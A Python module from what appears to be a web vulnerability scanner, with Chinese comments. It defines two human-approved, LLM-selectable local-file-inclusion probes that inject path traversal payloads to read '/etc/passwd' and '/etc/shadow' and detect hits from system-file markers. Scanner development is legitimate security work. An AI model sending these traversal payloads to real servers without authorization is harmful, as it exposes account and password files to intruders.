"""lfi_traversal_probe：本地文件包含验证型攻击函数（中危，需人工审批）。

验证逻辑：对候选参数注入路径穿越载荷读取 /etc/passwd，响应出现系统文件
特征行、清单声明标记、通用标记类返回（flag{...} 等）或受限正文形态
（key=[value] 等）即判定命中。
判定与检测器共用 `contracts/verdict.py` 的 `lfi_content_verdict`（不许各写一份）。

只读 GET，但主动读取服务器文件系统，影响面大于布尔/反射探测，
故归中危：run_scan 不自动执行，产出审批单等待人工批准/否决。

v0.2.0：出站改走 `gateway.send_attack()`。
v1.1.9：与检测器统一命中口径；声明标记随请求元数据 `lfi_markers` 传入；
通用标记类返回命中时追加一次未注入基线请求，排除页面原有文案。
"""
from __future__ import annotations

from webvuln.contracts.attack import AttackFunction, register_attack
from webvuln.contracts.verdict import LfiVerdict, lfi_content_verdict
from webvuln.detector.failures import PROBE_FAILURES
from webvuln.detector.lfi import declared_lfi_markers
from webvuln.models.schemas import (
    AttackFunctionMeta, AttackResult, FindingCandidate, HttpSpec, RiskLevel,
    VulnType, now_iso,
)

TRAVERSAL_PAYLOAD = "../../../../etc/passwd"
OS_INDICATOR = "root:x:0:0:"


def _excerpt_around(body: str, marker: str, fallback_len: int = 400) -> str:
    """命中标记时截取标记附近片段，否则退回响应开头。"""
    if marker:
        idx = (body or "").lower().find(marker.lower())
        if idx >= 0:
            return body[max(0, idx - 40): idx + len(marker) + 80]
    return (body or "")[:fallback_len]


@register_attack
class LFITraversalProbe(AttackFunction):
    meta = AttackFunctionMeta(
        name="lfi_traversal_probe",
        vuln_type=VulnType.LFI,
        risk_level=RiskLevel.MEDIUM,
        reversible=True,
        side_effects=(
            "1–2 次只读 GET 请求，路径穿越读取服务器文件系统"
            "（命中标记类/受限正文返回时追加一次未注入基线对照）"
        ),
        expected_signal=(
            "响应命中系统文件特征（root:x:0:0: 等）、清单声明标记或"
            "未注入基线中不存在的标记类返回（flag{...} 等）或受限正文（key=[value] 等）"
        ),
    )

    def execute(self, gateway, candidate: FindingCandidate, base: HttpSpec,
                decision_id: str) -> AttackResult:
        declared = declared_lfi_markers(None, base)
        spec = base.model_copy(update={
            "params": {**base.params,
                       candidate.parameter: base.params.get(candidate.parameter, "") + TRAVERSAL_PAYLOAD}
        })
        resp = gateway.send_attack(spec)
        verdict = lfi_content_verdict(resp.body, TRAVERSAL_PAYLOAD, declared)
        if verdict.needs_baseline:
            try:
                baseline = gateway.send_attack(base)
                verdict = lfi_content_verdict(
                    resp.body, TRAVERSAL_PAYLOAD, declared,
                    baseline_body=baseline.body)
            except PROBE_FAILURES:
                verdict = LfiVerdict(
                    False,
                    f"响应含标记类返回「{verdict.marker}」，但未注入基线不可得，"
                    "无法排除页面原有内容",
                )
        excerpt = _excerpt_around(
            resp.body, verdict.marker if verdict.matched else "")
        return AttackResult(
            decision_id=decision_id,
            request=spec,
            response_status=resp.status_code,
            response_excerpt=(f"[判定] {verdict.reason}\n" + excerpt)[:400],
            matched=verdict.matched,
            executed_at=now_iso(),
        )


SENSITIVE_FILE_PAYLOAD = "../../../../etc/shadow"
SENSITIVE_FILE_INDICATORS = ("root:x:0:0:", "daemon:x:", "www-data:x:")


@register_attack
class LFISensitiveFileProbe(AttackFunction):
    """敏感文件直探（v1.1.5）：直接尝试读取 `/etc/shadow` 一类口令文件。

    与 `lfi_traversal_probe`（读 `/etc/passwd`）互为白名单变体，让 LLM 可以在
    同一类型里按证据选择不同载荷；同样只读 GET、需人工审批。
    v1.1.9：判定与检测器共用 `lfi_content_verdict`，同样认声明标记与通用
    标记类返回（命中后者时补一次未注入基线对照）。
    """

    meta = AttackFunctionMeta(
        name="lfi_sensitive_file_probe",
        vuln_type=VulnType.LFI,
        risk_level=RiskLevel.MEDIUM,
        reversible=True,
        side_effects=(
            "1–2 次只读 GET 请求，尝试读取服务器口令文件 /etc/shadow"
            "（命中标记类/受限正文返回时追加一次未注入基线对照）"
        ),
        expected_signal=(
            "响应命中口令文件特征行（root:x:0:0: / daemon:x: 等）、清单声明标记或"
            "未注入基线中不存在的标记类返回（flag{...} 等）或受限正文（key=[value] 等）"
        ),
        signal_tags=("敏感文件", "sensitive_file", "shadow", "直探"),
    )

    def execute(self, gateway, candidate: FindingCandidate, base: HttpSpec,
                decision_id: str) -> AttackResult:
        declared = declared_lfi_markers(None, base)
        spec = base.model_copy(update={
            "params": {**base.params,
                       candidate.parameter: SENSITIVE_FILE_PAYLOAD}
        })
        resp = gateway.send_attack(spec)
        verdict = lfi_content_verdict(
            resp.body, SENSITIVE_FILE_PAYLOAD, declared,
            extra_indicators=SENSITIVE_FILE_INDICATORS)
        if verdict.needs_baseline:
            try:
                baseline = gateway.send_attack(base)
                verdict = lfi_content_verdict(
                    resp.body, SENSITIVE_FILE_PAYLOAD, declared,
                    baseline_body=baseline.body,
                    extra_indicators=SENSITIVE_FILE_INDICATORS)
            except PROBE_FAILURES:
                verdict = LfiVerdict(
                    False,
                    f"响应含标记类返回「{verdict.marker}」，但未注入基线不可得，"
                    "无法排除页面原有内容",
                )
        excerpt = _excerpt_around(
            resp.body, verdict.marker if verdict.matched else "")
        return AttackResult(
            decision_id=decision_id,
            request=spec,
            response_status=resp.status_code,
            response_excerpt=(f"[判定] {verdict.reason}\n" + excerpt)[:400],
            matched=verdict.matched,
            executed_at=now_iso(),
        )
